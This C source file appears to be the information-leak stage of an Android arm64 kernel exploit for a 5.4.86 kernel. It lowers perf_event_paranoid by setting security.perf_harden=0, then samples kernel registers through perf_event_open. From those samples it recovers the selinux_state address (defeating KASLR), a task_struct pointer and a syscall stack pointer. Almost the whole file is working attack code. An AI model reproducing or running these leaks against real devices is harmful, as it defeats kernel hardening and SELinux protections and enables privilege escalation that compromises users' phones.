#include "common.h"
#include <sys/system_properties.h>

/* leak.c -- perf_event_open based KASLR/data/stack leaks for ET 5.4.86
 *
 * All three leaks rely on PERF_COUNT_SW_CPU_CLOCK + PERF_SAMPLE_REGS_INTR,
 * the same primitive used by the reference 5.4.254 port.
 */

/* ET's AOSP init.rc maps:
 *   security.perf_harden=1  ->  /proc/sys/kernel/perf_event_paranoid = 3
 *   security.perf_harden=0  ->  /proc/sys/kernel/perf_event_paranoid = 1
 * The image ships security.perf_harden=1, so a shell (uid 2000) cannot
 * sample kernel IPs until we flip it back to 0 and wait for init. */
static int read_int_file(const char *path) {
  char b[32];
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t n = read(fd, b, sizeof(b) - 1);
  close(fd);
  if (n <= 0) return -1;
  b[n] = 0;
  return atoi(b);
}

int prepare_perf(void) {
  int p = read_int_file("/proc/sys/kernel/perf_event_paranoid");
  pr_info("perf_event_paranoid = %d\n", p);
  if (p <= 1) return 0;

  pr_info("lowering perf_event_paranoid via security.perf_harden=0...\n");
  if (__system_property_set("security.perf_harden", "0") != 0)
    pr_warning("__system_property_set(security.perf_harden) failed\n");

  for (int i = 0; i < 30; i++) {
    usleep(100000);
    p = read_int_file("/proc/sys/kernel/perf_event_paranoid");
    if (p >= 0 && p <= 1) {
      pr_success("perf_event_paranoid = %d (profiling enabled)\n", p);
      return 0;
    }
  }
  pr_error("perf still restricted (perf_event_paranoid=%d)\n", p);
  pr_error("run manually: adb shell setprop security.perf_harden 0\n");
  return -1;
}

#define MAX_VOTES 16

struct votes {
  uint64_t val[MAX_VOTES];
  unsigned cnt[MAX_VOTES];
};

static void vote_add(struct votes *v, uint64_t x) {
  unsigned i;
  for (i = 0; i < MAX_VOTES && v->val[i]; i++) {
    if (v->val[i] == x) { v->cnt[i]++; return; }
  }
  if (i == MAX_VOTES) return;
  v->val[i] = x;
  v->cnt[i] = 1;
}

static uint64_t vote_best(struct votes *v, unsigned *out_count) {
  uint64_t best = 0;
  unsigned best_count = 0, i;
  for (i = 0; i < MAX_VOTES; i++) {
    if (v->cnt[i] > best_count) {
      best = v->val[i];
      best_count = v->cnt[i];
    }
  }
  *out_count = best_count;
  return best;
}

static uint64_t ring_u64(const uint8_t *ring, uint64_t size, uint64_t pos) {
  uint64_t v, off = pos & (size - 1);
  if (off + 8 <= size) {
    memcpy(&v, ring + off, 8);
  } else {
    uint8_t b[8];
    uint64_t first = size - off;
    memcpy(b, ring + off, first);
    memcpy(b + first, ring, 8 - first);
    memcpy(&v, b, 8);
  }
  return v;
}

struct perf_ring {
  int fd;
  struct perf_event_mmap_page *m;
  size_t map_size;
  int ok;
};

static void perf_ring_open(struct perf_ring *r, uint64_t sample_period) {
  struct perf_event_attr a;
  memset(r, 0, sizeof(*r));
  r->fd = -1;

  memset(&a, 0, sizeof(a));
  a.type = PERF_TYPE_SOFTWARE;
  a.size = sizeof(a);
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = sample_period;
  /* Only IP + interrupted regs are needed; omitting TID/CALLCHAIN keeps the
   * per-sample record at ~288 bytes so the ring drains less often. */
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = ARM64_REG_MASK;
  a.disabled = 1;
  a.exclude_user = 1;
  a.exclude_hv = 1;

  r->fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
  if (r->fd < 0) {
    pr_error("perf_event_open failed: %s (perf_event_paranoid?)\n",
             strerror(errno));
    return;
  }

  long ps = sysconf(_SC_PAGESIZE);
  r->map_size = (size_t)ps * 129;
  r->m = mmap(NULL, r->map_size, PROT_READ | PROT_WRITE, MAP_SHARED, r->fd, 0);
  if (r->m == MAP_FAILED) {
    pr_error("perf mmap failed: %s\n", strerror(errno));
    close(r->fd);
    r->fd = -1;
    return;
  }
  ioctl(r->fd, PERF_EVENT_IOC_RESET, 0);
  r->ok = 1;
}

static void perf_ring_on(struct perf_ring *r) {
  ioctl(r->fd, PERF_EVENT_IOC_ENABLE, 0);
}

static void perf_ring_off(struct perf_ring *r) {
  ioctl(r->fd, PERF_EVENT_IOC_DISABLE, 0);
  __sync_synchronize();
}

static void perf_ring_close(struct perf_ring *r) {
  if (r->m && r->m != MAP_FAILED) munmap(r->m, r->map_size);
  if (r->fd >= 0) close(r->fd);
  r->fd = -1;
  r->m = NULL;
}

/* One sample record: u64 ip; u64 abi; u64 regs[33].
 * Returns the position of regs[0], or 0 if malformed. */
static uint64_t sample_regs_pos(const uint8_t *ring, uint64_t size,
                                uint64_t pos, uint64_t end,
                                uint64_t *ip_out) {
  uint64_t ip;
  if (pos + 8 > end) return 0;
  ip = ring_u64(ring, size, pos);
  pos += 8;
  if (pos + 8 > end) return 0;   /* abi */
  pos += 8;
  if (pos + ARM64_REG_COUNT * 8 > end) return 0;
  *ip_out = ip;
  return pos;
}

static void dump_samples(struct perf_ring *r,
                         void (*cb)(uint64_t ip, const uint64_t *regs, void *arg),
                         void *arg) {
  uint8_t *ring = (uint8_t *)r->m + r->m->data_offset;
  uint64_t size = r->m->data_size;
  uint64_t tail = r->m->data_tail;
  uint64_t head = r->m->data_head;

  while (tail + sizeof(struct perf_event_header) <= head) {
    struct perf_event_header h;
    uint64_t off = tail & (size - 1);
    if (off + sizeof(h) <= size) {
      memcpy(&h, ring + off, sizeof(h));
    } else {
      uint8_t b[sizeof(h)];
      size_t first = size - off;
      memcpy(b, ring + off, first);
      memcpy(b + first, ring, sizeof(h) - first);
      memcpy(&h, b, sizeof(h));
    }
    if (h.size < sizeof(h) || tail + h.size > head) break;

    if (h.type == PERF_RECORD_SAMPLE) {
      uint64_t ip = 0;
      uint64_t pos = sample_regs_pos(ring, size, tail + sizeof(h),
                                     tail + h.size, &ip);
      if (pos) {
        uint64_t regs[ARM64_REG_COUNT];
        uint64_t abi = ring_u64(ring, size, pos - 8);
        if (abi) {
          for (unsigned i = 0; i < ARM64_REG_COUNT; i++)
            regs[i] = ring_u64(ring, size, pos + i * 8);
          cb(ip, regs, arg);
        }
      }
    }
    tail += h.size;
  }
  r->m->data_tail = tail;
}

/* ---------- selinux_state leak ---------- */

struct selinux_arg {
  struct votes ip_filtered;
  struct votes any_ip;
  unsigned total, in_func, x8_hits;
};

static void selinux_cb(uint64_t ip, const uint64_t *regs, void *arg) {
  struct selinux_arg *a = arg;
  uint64_t x8 = regs[8];
  uint64_t text;

  a->total++;

  /* Slide-agnostic candidate: x8 is selinux_state, so text = x8 - OFF.
   * The arm64 kernel image is only guaranteed 64 KiB aligned (the bootloader
   * may pick a 64 KiB slide, not 2 MiB); requiring the resulting text to be
   * 64 KiB aligned is a strong filter (1/65536 for a random pointer) and
   * removes the dependency on a fixed low-21 KASLR value. */
  if (x8 < UINT64_C(0xffffff8000000000)) return;
  text = x8 - OFF_SELINUX_STATE;
  if (text < UINT64_C(0xffffff8000000000)) return;
  if (text & UINT64_C(0xffff)) return;

  a->x8_hits++;
  vote_add(&a->any_ip, x8);

  /* Once a candidate text is known, check whether this sample's IP is inside
   * sel_read_enforce() for that candidate. */
  if (ip >= text + OFF_SEL_READ_ENFORCE &&
      ip < text + OFF_SEL_READ_ENFORCE + UINT64_C(0x800)) {
    a->in_func++;
    vote_add(&a->ip_filtered, x8);
  }
}

uint64_t leak_selinux_state(void) {
  struct perf_ring r;
  struct selinux_arg a;
  struct votes best;
  unsigned cnt = 0;
  int enforce_fd;
  char b[8];

  memset(&a, 0, sizeof(a));
  pr_info("leaking selinux_state via perf sampling of sel_read_enforce...\n");

  enforce_fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (enforce_fd < 0) {
    pr_error("cannot open /sys/fs/selinux/enforce: %s\n", strerror(errno));
    return 0;
  }

  perf_ring_open(&r, 1000);
  if (!r.ok) { close(enforce_fd); return 0; }

  for (int c = 0; c < 20; c++) {
    perf_ring_on(&r);
    for (int i = 0; i < 500; i++) {
      (void)syscall(__NR_lseek, enforce_fd, 0, SEEK_SET);
      (void)syscall(__NR_read, enforce_fd, b, sizeof(b));
    }
    perf_ring_off(&r);
    dump_samples(&r, selinux_cb, &a);
  }
  close(enforce_fd);
  perf_ring_close(&r);

  pr_info("selinux perf stats: samples=%u in_func=%u x8_hits=%u\n",
          a.total, a.in_func, a.x8_hits);

  best = a.ip_filtered;
  cnt = 0;
  {
    uint64_t v = vote_best(&best, &cnt);
    if (cnt) {
      pr_success("selinux_state = 0x%016llx (ip-filtered votes=%u)\n",
                 (unsigned long long)v, cnt);
      return v;
    }
  }
  best = a.any_ip;
  {
    uint64_t v = vote_best(&best, &cnt);
    if (cnt) {
      pr_warning("selinux_state = 0x%016llx (fallback votes=%u)\n",
                 (unsigned long long)v, cnt);
      return v;
    }
  }
  pr_error("selinux_state leak failed (no candidate)\n");
  return 0;
}

/* ---------- Y task_struct leak ---------- */

struct task_arg {
  uint64_t task_state;
  struct votes v;
  unsigned total, in_win;
};

static void task_cb(uint64_t ip, const uint64_t *regs, void *arg) {
  struct task_arg *a = arg;
  uint64_t task;
  unsigned reg;

  a->total++;
  /* task_state(): x26 = task from +0x24 until it is reloaded with a string
   * pointer at +0x328 in this build. */
  if (ip < a->task_state || ip >= a->task_state + 0x320) return;
  a->in_win++;
  reg = (ip < a->task_state + 0x24) ? 3 : 26;
  task = regs[reg];
  if (task < UINT64_C(0xffffff8000000000) ||
      task >= UINT64_C(0xffffffc000000000))
    return;
  if (task & 7) return;
  vote_add(&a->v, task);
}

uint64_t leak_task_from_status(const char *status_path) {
  struct perf_ring r;
  struct task_arg a;
  unsigned cnt = 0;
  int status_fd;
  char status[4096];

  memset(&a, 0, sizeof(a));
  a.task_state = g_text + OFF_TASK_STATE;
  pr_info("leaking task_struct via perf sampling of task_state()...\n");

  status_fd = open(status_path, O_RDONLY | O_CLOEXEC);
  if (status_fd < 0) {
    pr_error("open %s failed: %s\n", status_path, strerror(errno));
    return 0;
  }

  perf_ring_open(&r, 10000);
  if (!r.ok) { close(status_fd); return 0; }

  for (int c = 0; c < 20; c++) {
    perf_ring_on(&r);
    for (int i = 0; i < 500; i++) {
      (void)syscall(__NR_lseek, status_fd, 0, SEEK_SET);
      (void)syscall(__NR_read, status_fd, status, sizeof(status));
    }
    perf_ring_off(&r);
    dump_samples(&r, task_cb, &a);
  }
  close(status_fd);
  perf_ring_close(&r);

  pr_info("task perf stats: samples=%u in_window=%u\n", a.total, a.in_win);

  uint64_t v = vote_best(&a.v, &cnt);
  if (!cnt) {
    pr_error("task_struct leak failed\n");
    return 0;
  }
  pr_success("task_struct = 0x%016llx (votes=%u)\n",
             (unsigned long long)v, cnt);
  return v;
}

/* ---------- syscall stack pointer leak ---------- */

struct sp_arg {
  uint64_t fwrpi;
  struct votes v;
  unsigned total, in_win;
};

static void sp_cb(uint64_t ip, const uint64_t *regs, void *arg) {
  struct sp_arg *a = arg;
  uint64_t sp, h;

  a->total++;
  if (ip < a->fwrpi + 0x10 || ip >= a->fwrpi + 0x5a0) return;
  a->in_win++;
  sp = regs[31];              /* PERF_REG_ARM64_SP */
  h = sp + 0x230;             /* __arm64_sys_futex + do_futex + fwrpi frames */
  if (h < UINT64_C(0xffffff8000000000)) return;
  if ((h & UINT64_C(0x3fff)) != STACK_H_LOW14) return;
  if (((h - FPSIMD_BASE_FROM_H) & ~UINT64_C(0x3fff)) != (h & ~UINT64_C(0x3fff)))
    return;
  vote_add(&a->v, h);
}

uint64_t leak_syscall_sp(void) {
  struct perf_ring r;
  struct sp_arg a;
  unsigned cnt = 0;
  volatile int a1 = 1, a2 = 0;

  memset(&a, 0, sizeof(a));
  a.fwrpi = g_text + OFF_FUTEX_WAIT_REQUEUE_PI;
  pr_info("leaking syscall sp via perf sampling of futex_wait_requeue_pi...\n");

  perf_ring_open(&r, 1000);
  if (!r.ok) return 0;

  for (int c = 0; c < 20; c++) {
    perf_ring_on(&r);
    for (int i = 0; i < 400; i++)
      (void)raw_futex(&a1, WAIT_REQUEUE_PI_PRIVATE, 0, 0, &a2, 0);
    perf_ring_off(&r);
    dump_samples(&r, sp_cb, &a);
  }

  perf_ring_close(&r);

  pr_info("sp perf stats: samples=%u in_window=%u\n", a.total, a.in_win);

  uint64_t v = vote_best(&a.v, &cnt);
  if (!cnt) {
    pr_error("syscall sp leak failed (expected H & 0x3fff == 0x%llx)\n",
             (unsigned long long)STACK_H_LOW14);
    return 0;
  }
  pr_success("syscall H = 0x%016llx (votes=%u)\n",
             (unsigned long long)v, cnt);
  return v;
}

/* ---------- on-device self test of the perf ring parser ---------- */

struct selftest_arg {
  uint64_t seen_ip[4];
  uint64_t seen_x8[4];
  unsigned seen;
};

static void selftest_cb(uint64_t ip, const uint64_t *regs, void *arg) {
  struct selftest_arg *a = arg;
  if (a->seen < 4) {
    a->seen_ip[a->seen] = ip;
    a->seen_x8[a->seen] = regs[8];
  }
  a->seen++;
}

static unsigned selftest_put(uint8_t *ring, unsigned size, unsigned off,
                             uint64_t ip, uint64_t x8) {
  struct perf_event_header h;
  unsigned total = 8 + 8 + 8 + ARM64_REG_COUNT * 8;
  unsigned pos = off;
  uint64_t v;

  h.type = PERF_RECORD_SAMPLE;
  h.misc = 0;
  h.size = (uint16_t)total;

  for (unsigned i = 0; i < sizeof(h); i++) ring[(pos + i) & (size - 1)] = ((uint8_t *)&h)[i];
  pos += sizeof(h);
  v = ip;
  for (unsigned i = 0; i < 8; i++) ring[(pos + i) & (size - 1)] = ((uint8_t *)&v)[i];
  pos += 8;
  v = 2; /* PERF_SAMPLE_REGS_ABI_64 */
  for (unsigned i = 0; i < 8; i++) ring[(pos + i) & (size - 1)] = ((uint8_t *)&v)[i];
  pos += 8;
  for (unsigned r = 0; r < ARM64_REG_COUNT; r++) {
    v = (r == 8) ? x8 : (UINT64_C(0x1000) + r);
    for (unsigned i = 0; i < 8; i++)
      ring[(pos + i) & (size - 1)] = ((uint8_t *)&v)[i];
    pos += 8;
  }
  return total;
}

int selftest_perf_parser(void) {
  const unsigned ring_size = 0x4000;
  const unsigned rec_size = 8 + 8 + 8 + ARM64_REG_COUNT * 8;
  uint8_t *buf = mmap(NULL, 0x8000, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (buf == MAP_FAILED) {
    pr_error("selftest mmap failed\n");
    return -1;
  }
  struct perf_event_mmap_page *m = (struct perf_event_mmap_page *)buf;
  uint8_t *ring = buf + 0x100;
  struct perf_ring r;
  struct selftest_arg a;
  unsigned log_pos;

  memset(buf, 0, 0x8000);
  memset(&a, 0, sizeof(a));
  m->data_offset = 0x100;
  m->data_size = ring_size;

  /* First sample starts 64 bytes before the end of the ring and wraps.
   * Second sample follows at the wrapped logical position. */
  log_pos = ring_size - 64;
  (void)selftest_put(ring, ring_size, log_pos, UINT64_C(0x1111222233334444),
                     UINT64_C(0xaaaabbbbccccdddd));
  log_pos += rec_size;
  (void)selftest_put(ring, ring_size, log_pos & (ring_size - 1),
                     UINT64_C(0x5555666677778888),
                     UINT64_C(0xeeeeffff00001111));
  log_pos += rec_size;

  m->data_tail = ring_size - 64;
  m->data_head = log_pos;

  memset(&r, 0, sizeof(r));
  r.fd = -1;
  r.m = m;
  r.map_size = 0x8000;
  r.ok = 1;

  dump_samples(&r, selftest_cb, &a);

  int ok = (a.seen == 2) &&
           (a.seen_ip[0] == UINT64_C(0x1111222233334444)) &&
           (a.seen_x8[0] == UINT64_C(0xaaaabbbbccccdddd)) &&
           (a.seen_ip[1] == UINT64_C(0x5555666677778888)) &&
           (a.seen_x8[1] == UINT64_C(0xeeeeffff00001111));

  if (ok)
    pr_success("perf ring parser selftest PASS (2 samples, incl. wrap)\n");
  else
    pr_error("perf ring parser selftest FAIL: seen=%u ip0=%llx x80=%llx ip1=%llx x81=%llx\n",
             a.seen, (unsigned long long)a.seen_ip[0],
             (unsigned long long)a.seen_x8[0],
             (unsigned long long)a.seen_ip[1],
             (unsigned long long)a.seen_x8[1]);

  munmap(buf, 0x8000);
  return ok ? 0 : -1;
}
